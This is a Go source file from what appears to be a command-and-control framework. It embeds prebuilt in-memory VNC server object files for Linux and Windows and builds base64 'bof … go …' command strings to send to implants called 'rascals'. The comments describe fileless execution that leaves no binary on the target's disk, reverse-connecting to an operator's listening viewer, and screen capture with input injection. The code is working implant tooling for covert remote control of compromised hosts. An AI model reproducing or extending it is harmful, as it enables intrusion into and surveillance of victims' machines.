// Package vncbof ships the prebuilt in-memory RFB/VNC server BOF and the
// helpers to dispatch it to a peer. The object files are compiled from
// bof-src/vncserver/ (see that directory's build.sh) and embedded here so the
// controller can hand a rascal a full VNC server that runs entirely in memory —
// no vncserver binary ever touches the target's disk.
//
// The BOF speaks RFB 3.8 (security type None) and encodes each rectangle as
// CopyRect or Hextile when the viewer offers those encodings, Raw otherwise.
// Measured at the demo target's 1280x800, a desktop-shaped frame costs 180,708
// bytes instead of Raw's 4,128,849 — 22.8x less — and a window dragged across
// the screen costs 24% less again, because CopyRect moves a region the viewer
// already has in sixteen bytes. See bof-src/vncserver/README.md for the tables
// and rfb_wire_test.go for the decoder that proves the pixels survived it.
// Once running, the BOF
// either dials back to an operator's listening viewer ("connect" / reverse VNC,
// e.g. `vncviewer -listen`) or listens on the target for an inbound viewer
// ("bind"). Screen capture + input injection use X11/XTest on Linux and
// GDI/SendInput on Windows.
package vncbof

import (
	"embed"
	"encoding/base64"
	"fmt"

	"internal/sync-mesh/pkg/bof"
)

//go:embed objs/vncserver.elf.x64.o objs/vncserver.elf.arm64.o objs/vncserver.coff.x64.o
var objFS embed.FS

// Object returns the embedded BOF object for the given target OS/arch. os is
// "linux" or "windows"; arch is "x64"/"amd64" or "arm64"/"aarch64".
//
// THERE IS NO macOS OBJECT, and the refusal names it rather than letting the
// caller fall through to Linux. bof-src/vncserver implements vnc_linux.c and
// vnc_windows.c; there is no vnc_darwin.c, so no Mach-O object exists to embed.
// Saying that here matters because the alternative is what used to happen: a
// darwin peer was relabelled as Linux upstream and received an ELF object, and
// the operator saw "parse Mach-O object: invalid magic number in record at byte
// 0x0" — which reads as a loader defect rather than as an unimplemented feature.
func Object(os, arch string) ([]byte, error) {
	var name string
	switch os {
	case "windows", "win":
		name = "objs/vncserver.coff.x64.o" // only x64 COFF is built
	case "linux", "":
		switch arch {
		case "arm64", "aarch64":
			name = "objs/vncserver.elf.arm64.o"
		default:
			name = "objs/vncserver.elf.x64.o"
		}
	case "darwin", "macos", "mac", "osx":
		return nil, fmt.Errorf("vncbof: macOS has no in-memory VNC-server BOF — " +
			"bof-src/vncserver builds for Linux and Windows only, so there is no Mach-O " +
			"object to load. Use VNC Connect (bind mode) against a listening :5900 on " +
			"the target instead")
	default:
		return nil, fmt.Errorf("vncbof: unsupported OS %q (want linux, windows; macOS "+
			"has no VNC BOF)", os)
	}
	data, err := objFS.ReadFile(name)
	if err != nil {
		return nil, fmt.Errorf("vncbof: embedded object %s missing: %w", name, err)
	}
	return data, nil
}

// BindWaitDefault mirrors BIND_WAIT_DEFAULT in bof-src/vncserver/*.c: how long
// a bind-mode server waits for a viewer before giving up. It is bounded because
// the BOF holds the implant's single BOF execution slot while it runs — an
// unbounded wait meant no other BOF could run on that host again.
const BindWaitDefault = 120

// BuildPayload returns the full `bof <base64_obj> go <base64_args>` command
// string to send to a rascal, with the default bind-mode viewer wait. mode is
// "connect" (reverse to a listening viewer) or "bind" (listen on the target).
// host/port describe the viewer (connect) or the target bind address (bind).
// Args are packed in the loader's Beacon format.
func BuildPayload(os, arch, mode, host string, port int) (string, error) {
	return BuildPayloadWait(os, arch, mode, host, port, 0)
}

// BuildPayloadWait is BuildPayload with the bind-mode viewer wait in seconds;
// 0 (or out of range) selects BindWaitDefault. It has no effect in connect mode,
// where the dial-back either succeeds or fails at once.
func BuildPayloadWait(os, arch, mode, host string, port, waitSecs int) (string, error) {
	obj, err := Object(os, arch)
	if err != nil {
		return "", err
	}
	if mode != "bind" {
		mode = "connect"
	}
	if waitSecs <= 0 || waitSecs > 3600 {
		waitSecs = BindWaitDefault
	}
	// Port and wait travel as decimal strings (Extract-consistent packing; the
	// BOF parses them with b_atoi). See bof-src/vncserver/bofdefs.h.
	args := bof.PackArgs(mode, host, fmt.Sprintf("%d", port), fmt.Sprintf("%d", waitSecs))
	return "bof " + base64.StdEncoding.EncodeToString(obj) + " go " +
		base64.StdEncoding.EncodeToString(args), nil
}
